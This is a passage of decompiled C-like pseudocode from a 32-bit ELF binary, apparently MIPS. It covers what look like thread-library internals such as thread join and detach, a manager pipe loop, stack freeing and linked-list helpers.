      uVar3 = 0;
    }
  }
  return uVar3;
}

// ---- FUN_00403b10 @ 00403b10 ----

undefined * FUN_00403b10(void)

{
  undefined *puVar1;
  undefined1 auStackX_0 [16];
  
  puVar1 = PTR_LOOP_00468f44;
  if ((auStackX_0 < *(undefined1 **)PTR_DAT_00469298) &&
     ((auStackX_0 < *(undefined1 **)PTR_DAT_0046930c ||
      (puVar1 = PTR_DAT_00469100, *(undefined1 **)PTR_DAT_00468eec <= auStackX_0)))) {
    if (*(int *)PTR_DAT_00469124 != 0) {
      puVar1 = (undefined *)(*(code *)PTR_FUN_00469340)();
      return puVar1;
    }
    puVar1 = (undefined *)(((uint)auStackX_0 | 0x1fffff) - 0x1df);
  }
  return puVar1;
}

// ---- FUN_00403ba0 @ 00403ba0 ----

undefined4 FUN_00403ba0(void)

{
  int iVar1;
  
  iVar1 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x3b10))();
  return *(undefined4 *)(iVar1 + 0x4c);
}

// ---- FUN_00403be4 @ 00403be4 ----

undefined4 FUN_00403be4(void)

{
  int iVar1;
  
  iVar1 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x3b10))();
  return *(undefined4 *)(iVar1 + 0x44);
}

// ---- FUN_00403c30 @ 00403c30 ----

void FUN_00403c30(int param_1,int param_2)

{
  undefined *UNRECOVERED_JUMPTABLE;
  
  if (param_2 == 0) {
    (*(code *)PTR_FUN_004692a8)(*(undefined4 *)(param_1 + 0x1c),param_1);
  }
  else if (*(char *)(param_1 + 0x40) != '\0') {
    return;
  }
  UNRECOVERED_JUMPTABLE = PTR_FUN_00468f0c;
  *(int *)(param_1 + 0x1bc) = param_2;
  if (param_2 != 0) {
    return;
  }
  (*(code *)UNRECOVERED_JUMPTABLE)(*(undefined4 *)(param_1 + 0x1c));
  return;
}

// ---- FUN_00403cc8 @ 00403cc8 ----

undefined * FUN_00403cc8(void)

{
  undefined *puVar1;
  undefined1 auStackX_0 [16];
  
  puVar1 = PTR_LOOP_00468f44;
  if ((auStackX_0 < *(undefined1 **)PTR_DAT_00469298) &&
     ((auStackX_0 < *(undefined1 **)PTR_DAT_0046930c ||
      (puVar1 = PTR_DAT_00469100, *(undefined1 **)PTR_DAT_00468eec <= auStackX_0)))) {
    if (*(int *)PTR_DAT_00469124 != 0) {
      puVar1 = (undefined *)(*(code *)PTR_FUN_00469340)();
      return puVar1;
    }
    puVar1 = (undefined *)(((uint)auStackX_0 | 0x1fffff) - 0x1df);
  }
  return puVar1;
}

// ---- FUN_00403d58 @ 00403d58 ----

bool FUN_00403d58(int param_1)

{
  undefined *puVar1;
  undefined4 uVar2;
  int iVar3;
  
  uVar2 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x3cc8))();
  (*(code *)PTR_FUN_004692a8)(param_1,uVar2);
  puVar1 = PTR_FUN_00468f0c;
  iVar3 = *(int *)(*(int *)(param_1 + 8) + 0x38);
  *(undefined4 *)(*(int *)(param_1 + 8) + 0x38) = 0;
  (*(code *)puVar1)(param_1);
  return iVar3 != 0;
}

// ---- thunk_FUN_0040917c @ 00403de0 ----

void thunk_FUN_0040917c(void)

{
  (*(code *)PTR_FUN_0046916c)();
  return;
}

// ---- FUN_00403dfc @ 00403dfc ----

undefined4 FUN_00403dfc(undefined4 param_1,undefined4 param_2)

{
  bool bVar1;
  undefined *puVar2;
  int iVar3;
  int iVar4;
  int *piVar5;
  uint uVar6;
  undefined4 *puVar7;
  int iVar8;
  undefined *puVar9;
  code *pcVar10;
  code *pcVar11;
  undefined4 uVar12;
  undefined1 auStack_1b8 [16];
  code *pcStack_1a8;
  int iStack_1a0;
  int iStack_19c;
  int iStack_198;
  int aiStack_194 [37];
  int iStack_100;
  undefined4 uStack_fc;
  int iStack_f8;
  undefined4 auStack_e0 [4];
  undefined *local_d0;
  undefined4 local_c8;
  int local_a8 [38];
  
  iVar3 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x3cc8))();
  puVar9 = PTR_FUN_004690dc;
  *(undefined1 *)(iVar3 + 0x40) = 1;
  *(undefined1 *)(iVar3 + 0x41) = 0;
  (*(code *)puVar9)(param_2);
  (*(code *)PTR_FUN_00469140)();
  (*(code *)PTR_FUN_004692a8)(*(undefined4 *)(iVar3 + 0x1c),iVar3);
  *(undefined4 *)(iVar3 + 0x30) = param_1;
  if ((*(int *)(iVar3 + 0x19c) != 0) &&
     (((*(uint *)PTR_DAT_00468f8c | *(uint *)(iVar3 + 0x1a0)) & 0x100) != 0)) {
    *(undefined4 *)(iVar3 + 0x1a8) = 9;
    puVar2 = PTR_FUN_00469220;
    puVar9 = PTR_DAT_00468f64;
    *(int *)(iVar3 + 0x1ac) = iVar3;
    *(int *)puVar9 = iVar3;
    (*(code *)puVar2)();
  }
  puVar9 = PTR_FUN_00468f0c;
  iVar8 = *(int *)(iVar3 + 0x38);
  *(undefined1 *)(iVar3 + 0x2c) = 1;
  (*(code *)puVar9)(*(undefined4 *)(iVar3 + 0x1c));
  if (iVar8 != 0) {
    (*(code *)PTR_FUN_00469384)(iVar8);
  }
  iVar8 = *(int *)PTR_PTR_00468de8;
  if ((iVar3 == iVar8) && (-1 < *(int *)PTR_DAT_004690a4)) {
    local_a8[1] = 3;
    local_a8[0] = iVar8;
    do {
      iVar4 = (*(code *)PTR_FUN_00468dd0)(*(undefined4 *)PTR_DAT_004690a4,local_a8,0x94);
      if (iVar4 != -1) break;
      piVar5 = (int *)(*(code *)PTR_FUN_00468e48)();
    } while (*piVar5 == 4);
    (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x3de0))(iVar8);
    (*(code *)PTR_FUN_00468e3c)(0);
  }
  uVar12 = 0x403fd4;
  uVar6 = 0;
  puVar9 = PTR_FUN_00468e08;
  (*(code *)PTR_FUN_00468e08)();
  local_d0 = puVar9 + 0x6cb5c;
  puVar7 = auStack_e0;
  pcVar10 = *(code **)(puVar9 + 0x652b4);
  local_c8 = uVar12;
  (*pcVar10)();
  pcStack_1a8 = pcVar10 + 0x6cb34;
  iStack_100 = iVar8;
  uStack_fc = param_1;
  iStack_f8 = iVar3;
  iStack_1a0 = (*(code *)(*(int *)(pcVar10 + 0x64b58) + 0x3cc8))();
  iVar8 = (uVar6 & 0x3ff) * 0x10 + *(int *)(pcStack_1a8 + -0x796c);
  iStack_198 = *(int *)(pcStack_1a8 + -0x7fdc) + 0x3d58;
  iStack_19c = iVar8;
  (**(code **)(pcStack_1a8 + -0x7888))(iVar8,iStack_1a0);
  iVar3 = *(int *)(iVar8 + 8);
  if ((iVar3 == 0) || (*(uint *)(iVar3 + 0x10) != uVar6)) {
    (**(code **)(pcStack_1a8 + -0x7c24))(iVar8);
    return 3;
  }
  if (iVar3 == iStack_1a0) {
    (**(code **)(pcStack_1a8 + -0x7c24))(iVar8);
    return 0x2d;
  }
  if ((*(char *)(iVar3 + 0x2d) != '\0') || (*(int *)(iVar3 + 0x38) != 0)) {
    (**(code **)(pcStack_1a8 + -0x7c24))(iVar8);
    return 0x16;
  }
  if (*(char *)(iVar3 + 0x2c) != '\0') goto LAB_00404244;
  (*(code *)(*(int *)(pcStack_1a8 + -0x7fdc) + 0x3c30))(iStack_1a0,&iStack_19c);
  if ((*(char *)(iStack_1a0 + 0x42) == '\0') || (bVar1 = true, *(char *)(iStack_1a0 + 0x40) != '\0')
     ) {
    bVar1 = false;
    *(int *)(iVar3 + 0x38) = iStack_1a0;
  }
  (**(code **)(pcStack_1a8 + -0x7c24))(iVar8);
  iVar4 = *(int *)(pcStack_1a8 + -0x7fdc);
  if (bVar1) {
    (*(code *)(iVar4 + 0x3c30))(iStack_1a0,0);
    pcVar11 = *(code **)(pcStack_1a8 + -0x78a8);
LAB_00404228:
    pcVar10 = pcStack_1a8;
    (*pcVar11)(0xffffffff,auStack_1b8);
  }
  else {
    (*(code *)(*(int *)(pcStack_1a8 + -0x7fdc) + 0x3de0))(iStack_1a0);
    (*(code *)(iVar4 + 0x3c30))(iStack_1a0,0);
    pcVar10 = pcStack_1a8;
    if ((*(char *)(iStack_1a0 + 0x1b8) != '\0') && (*(char *)(iStack_1a0 + 0x40) == '\0')) {
      pcVar11 = *(code **)(pcStack_1a8 + -0x78a8);
      *(undefined1 *)(iStack_1a0 + 0x1b8) = 0;
      goto LAB_00404228;
    }
  }
  (**(code **)(pcVar10 + -0x7888))(iVar8,iStack_1a0);
LAB_00404244:
  pcVar10 = pcStack_1a8;
  if (puVar7 != (undefined4 *)0x0) {
    *puVar7 = *(undefined4 *)(iVar3 + 0x30);
  }
  (**(code **)(pcVar10 + -0x7c24))(iVar8);
  if (-1 < **(int **)(pcStack_1a8 + -0x7a8c)) {
    aiStack_194[0] = iStack_1a0;
    aiStack_194[1] = 1;
    aiStack_194[2] = uVar6;
    do {
      iVar3 = (**(code **)(pcStack_1a8 + -0x7d60))
                        (**(undefined4 **)(pcStack_1a8 + -0x7a8c),aiStack_194,0x94);
      if (iVar3 != -1) {
        return 0;
      }
      piVar5 = (int *)(**(code **)(pcStack_1a8 + -0x7ce8))();
    } while (*piVar5 == 4);
  }
  return 0;
}

// ---- FUN_00403ffc @ 00403ffc ----

undefined4 FUN_00403ffc(uint param_1,undefined4 *param_2)

{
  bool bVar1;
  undefined *puVar2;
  int iVar3;
  int *piVar4;
  int iVar5;
  undefined *puVar6;
  code *pcVar7;
  undefined1 auStack_d8 [16];
  undefined *local_bc;
  undefined *local_b8;
  int local_b4 [37];
  
  iVar3 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x3cc8))();
  puVar6 = PTR_DAT_004691c4 + (param_1 & 0x3ff) * 0x10;
  local_b8 = PTR_Elf32_Ehdr_00468b54 + 0x3d58;
  local_bc = puVar6;
  (*(code *)PTR_FUN_004692a8)(puVar6,iVar3);
  iVar5 = *(int *)(puVar6 + 8);
  if ((iVar5 == 0) || (*(uint *)(iVar5 + 0x10) != param_1)) {
    (*(code *)PTR_FUN_00468f0c)(puVar6);
    return 3;
  }
  if (iVar5 == iVar3) {
    (*(code *)PTR_FUN_00468f0c)(puVar6);
    return 0x2d;
  }
  if ((*(char *)(iVar5 + 0x2d) != '\0') || (*(int *)(iVar5 + 0x38) != 0)) {
    (*(code *)PTR_FUN_00468f0c)(puVar6);
    return 0x16;
  }
  if (*(char *)(iVar5 + 0x2c) != '\0') goto LAB_00404244;
  (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x3c30))(iVar3,&local_bc);
  if ((*(char *)(iVar3 + 0x42) == '\0') || (bVar1 = true, *(char *)(iVar3 + 0x40) != '\0')) {
    bVar1 = false;
    *(int *)(iVar5 + 0x38) = iVar3;
  }
  (*(code *)PTR_FUN_00468f0c)(puVar6);
  puVar2 = PTR_Elf32_Ehdr_00468b54;
  if (bVar1) {
    (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x3c30))(iVar3,0);
    pcVar7 = (code *)PTR_FUN_00469288;
LAB_00404228:
    (*pcVar7)(0xffffffff,auStack_d8);
  }
  else {
    (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x3de0))(iVar3);
    (*(code *)(puVar2 + 0x3c30))(iVar3,0);
    pcVar7 = (code *)PTR_FUN_00469288;
    if ((*(char *)(iVar3 + 0x1b8) != '\0') && (*(char *)(iVar3 + 0x40) == '\0')) {
      *(undefined1 *)(iVar3 + 0x1b8) = 0;
      goto LAB_00404228;
    }
  }
  (*(code *)PTR_FUN_004692a8)(puVar6,iVar3);
LAB_00404244:
  if (param_2 != (undefined4 *)0x0) {
    *param_2 = *(undefined4 *)(iVar5 + 0x30);
  }
  (*(code *)PTR_FUN_00468f0c)(puVar6);
  if (-1 < *(int *)PTR_DAT_004690a4) {
    local_b4[1] = 1;
    local_b4[0] = iVar3;
    local_b4[2] = param_1;
    do {
      iVar3 = (*(code *)PTR_FUN_00468dd0)(*(undefined4 *)PTR_DAT_004690a4,local_b4,0x94);
      if (iVar3 != -1) {
        return 0;
      }
      piVar4 = (int *)(*(code *)PTR_FUN_00468e48)();
    } while (*piVar4 == 4);
  }
  return 0;
}

// ---- FUN_0040430c @ 0040430c ----

undefined4 FUN_0040430c(uint param_1)

{
  char cVar1;
  undefined *puVar2;
  undefined4 uVar3;
  int *piVar4;
  int iVar5;
  undefined *puVar6;
  undefined4 local_a8;
  undefined4 local_a4;
  uint local_a0;
  
  puVar6 = PTR_DAT_004691c4 + (param_1 & 0x3ff) * 0x10;
  (*(code *)PTR_FUN_004692a8)(puVar6,0);
  puVar2 = PTR_FUN_00468f0c;
  iVar5 = *(int *)(puVar6 + 8);
  if ((iVar5 == 0) || (*(uint *)(iVar5 + 0x10) != param_1)) {
    (*(code *)PTR_FUN_00468f0c)(puVar6);
    uVar3 = 3;
  }
  else if (*(char *)(iVar5 + 0x2d) == '\0') {
    if (*(int *)(iVar5 + 0x38) == 0) {
      cVar1 = *(char *)(iVar5 + 0x2c);
      *(undefined1 *)(iVar5 + 0x2d) = 1;
      (*(code *)puVar2)(puVar6);
      uVar3 = 0;
      if ((cVar1 != '\0') && (uVar3 = 0, -1 < *(int *)PTR_DAT_004690a4)) {
        local_a8 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x3cc8))();
        local_a4 = 1;
        local_a0 = param_1;
        do {
          iVar5 = (*(code *)PTR_FUN_00468dd0)(*(undefined4 *)PTR_DAT_004690a4,&local_a8,0x94);
          if (iVar5 != -1) {
            return 0;
          }
          piVar4 = (int *)(*(code *)PTR_FUN_00468e48)();
          uVar3 = 0;
        } while (*piVar4 == 4);
      }
    }
    else {
      (*(code *)PTR_FUN_00468f0c)(puVar6);
      uVar3 = 0;
    }
  }
  else {
    (*(code *)PTR_FUN_00468f0c)(puVar6);
    uVar3 = 0x16;
  }
  return uVar3;
}

// ---- FUN_004044a0 @ 004044a0 ----

void FUN_004044a0(int param_1)

{
  undefined *puVar1;
  int iVar2;
  int local_18 [2];
  
  if (*(int *)(PTR_DAT_00469100 + 0x18) < param_1) {
    iVar2 = (*(code *)PTR_FUN_00469070)(1);
    puVar1 = PTR_DAT_00469100;
    local_18[0] = param_1;
    if (param_1 < iVar2) {
      local_18[0] = param_1 + 1;
    }
    (*(code *)PTR_FUN_0046924c)(*(undefined4 *)(PTR_DAT_00469100 + 0x14),1,local_18);
    *(int *)(puVar1 + 0x18) = param_1;
  }
  return;
}

// ---- FUN_00404530 @ 00404530 ----

void FUN_00404530(void)

{
  bool bVar1;
  int iVar2;
  int *piVar3;
  undefined4 local_a0;
  undefined4 local_9c;
  
  bVar1 = false;
  if (*(int *)(PTR_00468b48 + -0x6a00) == 0) {
    bVar1 = *(int *)(PTR_00468b48 + -0x69fc) != 0;
  }
  *(undefined4 *)(PTR_00468b48 + -0x6a00) = 1;
  if (bVar1) {
    local_9c = 6;
    local_a0 = 0;
    do {
      iVar2 = (*(code *)PTR_FUN_00468dd0)(*(undefined4 *)PTR_DAT_004690a4,&local_a0,0x94);
      if (iVar2 != -1) {
        return;
      }
      piVar3 = (int *)(*(code *)PTR_FUN_00468e48)();
    } while (*piVar3 == 4);
  }
  return;
}

// ---- FUN_004045e8 @ 004045e8 ----

void FUN_004045e8(undefined4 param_1,int param_2)

{
  undefined4 *puVar1;
  
  for (puVar1 = (undefined4 *)**(undefined4 **)PTR_PTR_00468de8;
      puVar1 != *(undefined4 **)PTR_PTR_00468de8; puVar1 = (undefined4 *)*puVar1) {
    (*(code *)PTR_FUN_00469148)(puVar1[5],param_1);
  }
  if (param_2 != 0) {
    (*(code *)PTR_FUN_00469148)(puVar1[5]);
    return;
  }
  return;
}

// ---- FUN_00404690 @ 00404690 ----

void FUN_00404690(int param_1)

{
  undefined4 uVar1;
  int *piVar2;
  int iVar3;
  undefined4 *puVar4;
  int iVar5;
  undefined4 *puVar6;
  undefined *puVar7;
  code *pcVar8;
  code *pcVar9;
  undefined1 auStack_b8 [16];
  undefined4 local_a0;
  int local_9c [37];
  
  uVar1 = (*(code *)PTR_FUN_004692b8)();
  puVar7 = PTR_FUN_00468d30;
  *(undefined4 *)(param_1 + 0x14) = uVar1;
  (*(code *)puVar7)(3,param_1 + 100,0);
  iVar3 = *(int *)(param_1 + 0xe4);
  puVar4 = (undefined4 *)(param_1 + 0xe8);
  if (iVar3 < 0) {
    iVar3 = 0;
    if (*(int *)(PTR_DAT_00469100 + 0x18) < 1) goto LAB_00404730;
    uVar1 = *(undefined4 *)(param_1 + 0x14);
    local_a0 = 0;
    puVar4 = &local_a0;
  }
  else {
    uVar1 = *(undefined4 *)(param_1 + 0x14);
  }
  (*(code *)PTR_FUN_0046924c)(uVar1,iVar3,puVar4);
LAB_00404730:
  if ((*(int *)PTR_DAT_00468d70 != 0) && (0 < *(int *)PTR_DAT_00469270)) {
    local_9c[1] = 5;
    local_9c[0] = param_1;
    do {
      iVar3 = (*(code *)PTR_FUN_00468dd0)(*(undefined4 *)PTR_DAT_004690a4,local_9c,0x94);
      if (iVar3 != -1) break;
      piVar2 = (int *)(*(code *)PTR_FUN_00468e48)();
    } while (*piVar2 == 4);
    (*(code *)PTR_FUN_0046916c)(param_1);
  }
  iVar3 = (**(code **)(param_1 + 0x5c))(*(undefined4 *)(param_1 + 0x60));
  puVar7 = PTR_FUN_00469288;
  (*(code *)PTR_FUN_00469288)(iVar3,auStack_b8);
  uVar1 = (**(code **)(puVar7 + 0x64ac8))();
  pcVar8 = *(code **)(puVar7 + 0x64ab8);
  *(undefined4 *)(iVar3 + 0x14) = uVar1;
  (*pcVar8)(*(undefined4 *)(iVar3 + 0x1c),0);
  (**(code **)(puVar7 + 0x6471c))(*(undefined4 *)(iVar3 + 0x1c));
  pcVar8 = (code *)(*(int *)(puVar7 + 0x64364) + 0x4690);
  (*pcVar8)();
  iVar5 = (*(uint *)(iVar3 + 0x10) & 0x3ff) * 0x10 + *(int *)(pcVar8 + 0x6495c);
  (**(code **)(pcVar8 + 0x64a40))(iVar5,0);
  pcVar9 = *(code **)(pcVar8 + 0x646a4);
  *(undefined4 *)(iVar5 + 0xc) = 0xffffffff;
  *(undefined4 *)(iVar5 + 8) = 0;
  (*pcVar9)(iVar5);
  **(int **)(pcVar8 + 0x64858) = **(int **)(pcVar8 + 0x64858) + -1;
  puVar4 = *(undefined4 **)(iVar3 + 0x1c0);
  while (pcVar9 = *(code **)(pcVar8 + 0x644cc), puVar4 != (undefined4 *)0x0) {
    puVar6 = (undefined4 *)*puVar4;
    (*pcVar9)(puVar4);
    puVar4 = puVar6;
  }
  puVar4 = *(undefined4 **)(iVar3 + 0x1c4);
  while (puVar4 != (undefined4 *)0x0) {
    puVar6 = (undefined4 *)*puVar4;
    (*pcVar9)(puVar4);
    pcVar9 = *(code **)(pcVar8 + 0x644cc);
    puVar4 = puVar6;
  }
  if ((iVar3 != *(int *)(pcVar8 + 0x646dc)) && (*(int *)(iVar3 + 0x188) == 0)) {
    if (*(int *)(iVar3 + 400) != 0) {
      (**(code **)(pcVar8 + 0x64aac))(*(undefined4 *)(iVar3 + 0x18c));
    }
    (**(code **)(pcVar8 + 0x64aac))(iVar3 + -0x1ffe20,0x200000);
    return;
  }
  return;
}

// ---- FUN_00404868 @ 00404868 ----

void FUN_00404868(undefined *param_1)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  
  puVar2 = PTR_DAT_004691c4 + (*(uint *)(param_1 + 0x10) & 0x3ff) * 0x10;
  (*(code *)PTR_FUN_004692a8)(puVar2,0);
  puVar1 = PTR_FUN_00468f0c;
  *(undefined4 *)(puVar2 + 0xc) = 0xffffffff;
  *(undefined4 *)(puVar2 + 8) = 0;
  (*(code *)puVar1)(puVar2);
  *(int *)PTR_DAT_004690c0 = *(int *)PTR_DAT_004690c0 + -1;
  puVar4 = *(undefined4 **)(param_1 + 0x1c0);
  while (puVar4 != (undefined4 *)0x0) {
    puVar3 = (undefined4 *)*puVar4;
    (*(code *)PTR_FUN_00468d34)(puVar4);
    puVar4 = puVar3;
  }
  puVar4 = *(undefined4 **)(param_1 + 0x1c4);
  while (puVar4 != (undefined4 *)0x0) {
    puVar3 = (undefined4 *)*puVar4;
    (*(code *)PTR_FUN_00468d34)(puVar4);
    puVar4 = puVar3;
  }
  if ((param_1 != PTR_LOOP_00468f44) && (*(int *)(param_1 + 0x188) == 0)) {
    if (*(int *)(param_1 + 400) != 0) {
      (*(code *)PTR_FUN_00469314)(*(undefined4 *)(param_1 + 0x18c));
    }
    (*(code *)PTR_FUN_00469314)(param_1 + -0x1ffe20,0x200000);
    return;
  }
  return;
}

// ---- thunk_FUN_00409154 @ 004049c8 ----

void thunk_FUN_00409154(void)

{
  (*(code *)PTR_FUN_00469384)();
  return;
}

// ---- FUN_004049e4 @ 004049e4 ----

void FUN_004049e4(void)

{
  char cVar1;
  undefined *puVar2;
  undefined *puVar3;
  int iVar4;
  int *piVar5;
  int *piVar6;
  uint local_18 [2];
  
  do {
    iVar4 = (*(code *)PTR_FUN_00468f10)(0xffffffff,local_18,0x80000001);
    puVar2 = PTR_FUN_004692a8;
    if (iVar4 < 1) {
      return;
    }
    piVar5 = (int *)**(int **)PTR_PTR_00468de8;
    do {
      piVar6 = piVar5;
      if (piVar6 == *(int **)PTR_PTR_00468de8) goto LAB_00404afc;
      piVar5 = (int *)*piVar6;
    } while (piVar6[5] != iVar4);
    piVar5[1] = piVar6[1];
    iVar4 = piVar6[7];
    *(int **)piVar6[1] = piVar5;
    (*(code *)puVar2)(iVar4,0);
    *(undefined1 *)((int)piVar6 + 0x2e) = 1;
    if ((piVar6[0x67] != 0) && (((*(uint *)PTR_DAT_00468f8c | piVar6[0x68]) & 0x800) != 0)) {
      piVar6[0x6a] = 0xc;
      puVar3 = PTR_DAT_00468f64;
      puVar2 = PTR_FUN_00468ed0;
      piVar6[0x6b] = (int)piVar6;
      *(int **)puVar3 = piVar6;
      (*(code *)puVar2)();
    }
    cVar1 = *(char *)((int)piVar6 + 0x2d);
    (*(code *)PTR_FUN_00468f0c)(piVar6[7]);
    if (cVar1 != '\0') {
      (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x4868))(piVar6);
    }
LAB_00404afc:
    if ((*(int *)(PTR_00468b48 + -0x69fc) != 0) &&
       ((int *)**(int **)PTR_PTR_00468de8 == *(int **)PTR_PTR_00468de8)) {
      (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x49c8))();
    }
    if (0 < (int)(((local_18[0] & 0x7f) + 1) * 0x1000000) >> 0x19) {
      (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x45e8))(local_18[0] & 0x7f,1);
      (*(code *)PTR_FUN_00468e08)(0);
    }
  } while( true );
}

// ---- FUN_00404bd4 @ 00404bd4 ----

void FUN_00404bd4(undefined4 param_1)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined *puVar3;
  int iVar4;
  int *piVar5;
  int iVar6;
  code *pcVar7;
  undefined4 local_160;
  undefined2 local_15c;
  ushort local_15a;
  undefined1 auStack_158 [128];
  undefined1 local_d8 [4];
  uint local_d4;
  undefined1 *local_30;
  
  puVar2 = PTR_DAT_00469100;
  puVar1 = PTR_FUN_0046903c;
  puVar3 = PTR_DAT_00469100 + 0x50;
  *(undefined **)(PTR_DAT_00469100 + 0x44) = PTR_DAT_00469100 + 0x48;
  *(undefined **)(puVar2 + 0x4c) = puVar3;
  (*(code *)puVar1)(auStack_158);
  (*(code *)PTR_FUN_00468e30)(auStack_158,*(undefined4 *)PTR_DAT_00468e00);
  (*(code *)PTR_FUN_00468e30)(auStack_158,5);
  if ((*(int *)PTR_DAT_00468d70 != 0) && (0 < *(int *)PTR_DAT_00469270)) {
    (*(code *)PTR_FUN_00468e30)(auStack_158);
  }
  (*(code *)PTR_FUN_00468d30)(3,auStack_158,0);
  (*(code *)PTR_FUN_00469108)(*(undefined4 *)(*(int *)PTR_PTR_00468de8 + 0x18));
  do {
    local_30 = local_d8;
    iVar4 = (*(code *)PTR_FUN_004691fc)(param_1,local_30,0x94);
    if (iVar4 != -1) break;
    piVar5 = (int *)(*(code *)PTR_FUN_00468e48)();
  } while (*piVar5 == 4);
  local_15c = 1;
  local_160 = param_1;
  do {
    do {
      while( true ) {
        iVar4 = (*(code *)PTR_FUN_00468f80)(&local_160,1,2000);
        iVar6 = (*(code *)PTR_FUN_00468fa0)();
        puVar1 = PTR_Elf32_Ehdr_00468b54;
        if (iVar6 != 1) break;
        (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x45e8))(9,0);
        (*(code *)PTR_FUN_00468e08)(0);
        pcVar7 = (code *)(PTR_Elf32_Ehdr_00468b54 + 0x49e4);
        *(undefined4 *)(PTR_00468b48 + -0x69fc) = 1;
        (*pcVar7)();
        if ((int *)**(int **)PTR_PTR_00468de8 == *(int **)PTR_PTR_00468de8) {
          (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x49c8))();
        }
      }
      if (*(int *)(PTR_00468b48 + -0x6a00) != 0) {
        *(undefined4 *)(PTR_00468b48 + -0x6a00) = 0;
        (*(code *)(puVar1 + 0x49e4))(9);
      }
    } while ((iVar4 != 1) || ((local_15a & 1) == 0));
    (*(code *)PTR_FUN_004691fc)(param_1,local_30,0x94);
  } while (5 < local_d4);
  (*(code *)(&_gp_1 + *(int *)(PTR_LAB_00468b50 + local_d4 * 4 + 0x1470)))();
  return;
}

// ---- FUN_00405658 @ 00405658 ----

void FUN_00405658(undefined4 *param_1)

{
  for (; param_1 != (undefined4 *)0x0; param_1 = (undefined4 *)param_1[1]) {
    (*(code *)*param_1)();
  }
  return;
}

// ---- FUN_004056a4 @ 004056a4 ----

int FUN_004056a4(void)

{
  undefined *puVar1;
  undefined *puVar2;
  int iVar3;
  undefined4 uVar4;
  code *pcVar5;
  undefined4 uVar6;
  undefined1 auStack_28 [8];
  
  puVar1 = PTR_00468b48;
  (*(code *)PTR_FUN_0046934c)(PTR_00468b48 + -0x69f0);
  pcVar5 = (code *)(PTR_Elf32_Ehdr_00468b54 + 0x5658);
  uVar6 = *(undefined4 *)(PTR_00468b48 + -0x69d4);
  uVar4 = *(undefined4 *)(PTR_00468b48 + -0x69d0);
  (*pcVar5)(*(undefined4 *)(PTR_00468b48 + -0x69d8));
  puVar2 = PTR_FUN_00469274;
  (*(code *)PTR_FUN_00468ea4)();
  (*(code *)PTR_FUN_0046934c)(PTR_DAT_00468f1c);
  (*(code *)PTR_FUN_0046934c)(PTR_DAT_0046922c);
  iVar3 = (*(code *)PTR_FUN_00468edc)();
  if (iVar3 == 0) {
    if (puVar2 != (undefined *)0x0) {
      (*(code *)PTR_FUN_00469010)(auStack_28);
      (*(code *)PTR_FUN_004692e0)(auStack_28,0);
      (*(code *)PTR_FUN_00469274)(PTR_DAT_0046922c,auStack_28);
      (*(code *)PTR_FUN_004693a8)(auStack_28);
    }
    (*(code *)PTR_FUN_00469274)(PTR_DAT_00468f1c,0);
    if (puVar2 != (undefined *)0x0) {
      (*(code *)PTR_FUN_00469010)(auStack_28);
      (*(code *)PTR_FUN_004692e0)(auStack_28,0);
      (*(code *)PTR_FUN_00469274)(puVar1 + -0x69f0,auStack_28);
      (*(code *)PTR_FUN_004693a8)(auStack_28);
    }
    (*(code *)PTR_FUN_00469294)();
    (*(code *)PTR_FUN_004692e8)();
    (*(code *)PTR_FUN_00469114)();
    uVar4 = uVar6;
  }
  else {
    (*(code *)PTR_FUN_00469164)(PTR_DAT_0046922c);
    (*(code *)PTR_FUN_00469164)(PTR_DAT_00468f1c);
    (*(code *)PTR_FUN_00469164)(puVar1 + -0x69f0);
    (*(code *)PTR_FUN_00468ee8)();
  }
  (*pcVar5)(uVar4);
  return iVar3;
}

// ---- thunk_FUN_004056a4 @ 00405964 ----

void thunk_FUN_004056a4(void)

{
  (*(code *)PTR_FUN_00468b58)();
  return;
}

// ---- FUN_00405aa0 @ 00405aa0 ----

void FUN_00405aa0(int *param_1,int param_2)

{
  int iVar1;
  
  do {
    iVar1 = *param_1;
    if (iVar1 == 0) {
LAB_00405adc:
      *param_1 = param_2;
      return;
    }
    if (*(int *)(iVar1 + 0x18) < *(int *)(param_2 + 0x18)) {
      *(int *)(param_2 + 8) = iVar1;
      goto LAB_00405adc;
    }
    param_1 = (int *)(iVar1 + 8);
  } while( true );
}

// ---- thunk_FUN_00405b0c @ 00405ae4 ----

undefined4 thunk_FUN_00405b0c(int *param_1,int param_2)

{
  int iVar1;
  
  while( true ) {
    iVar1 = *param_1;
    if (iVar1 == 0) {
      return 0;
    }
    if (iVar1 == param_2) break;
    param_1 = (int *)(iVar1 + 8);
  }
  *param_1 = *(int *)(iVar1 + 8);
  *(undefined4 *)(iVar1 + 8) = 0;
  return 1;
}

// ---- FUN_00405b0c @ 00405b0c ----

undefined4 FUN_00405b0c(int *param_1,int param_2)

{
  int iVar1;
  
  while( true ) {
    iVar1 = *param_1;
    if (iVar1 == 0) {
      return 0;
    }
    if (iVar1 == param_2) break;
    param_1 = (int *)(iVar1 + 8);
  }
  *param_1 = *(int *)(iVar1 + 8);
  *(undefined4 *)(iVar1 + 8) = 0;
  return 1;
}

// ---- FUN_00405b38 @ 00405b38 ----

void FUN_00405b38(int param_1,int param_2)

{
  undefined *UNRECOVERED_JUMPTABLE;
  
  if (param_2 == 0) {
    (*(code *)PTR_FUN_004692a8)(*(undefined4 *)(param_1 + 0x1c),param_1);
  }
  else if (*(char *)(param_1 + 0x40) != '\0') {
    return;
  }
  UNRECOVERED_JUMPTABLE = PTR_FUN_00468f0c;
  *(int *)(param_1 + 0x1bc) = param_2;
  if (param_2 != 0) {
    return;
  }
  (*(code *)UNRECOVERED_JUMPTABLE)(*(undefined4 *)(param_1 + 0x1c));
  return;
}

// ---- FUN_00405bd0 @ 00405bd0 ----

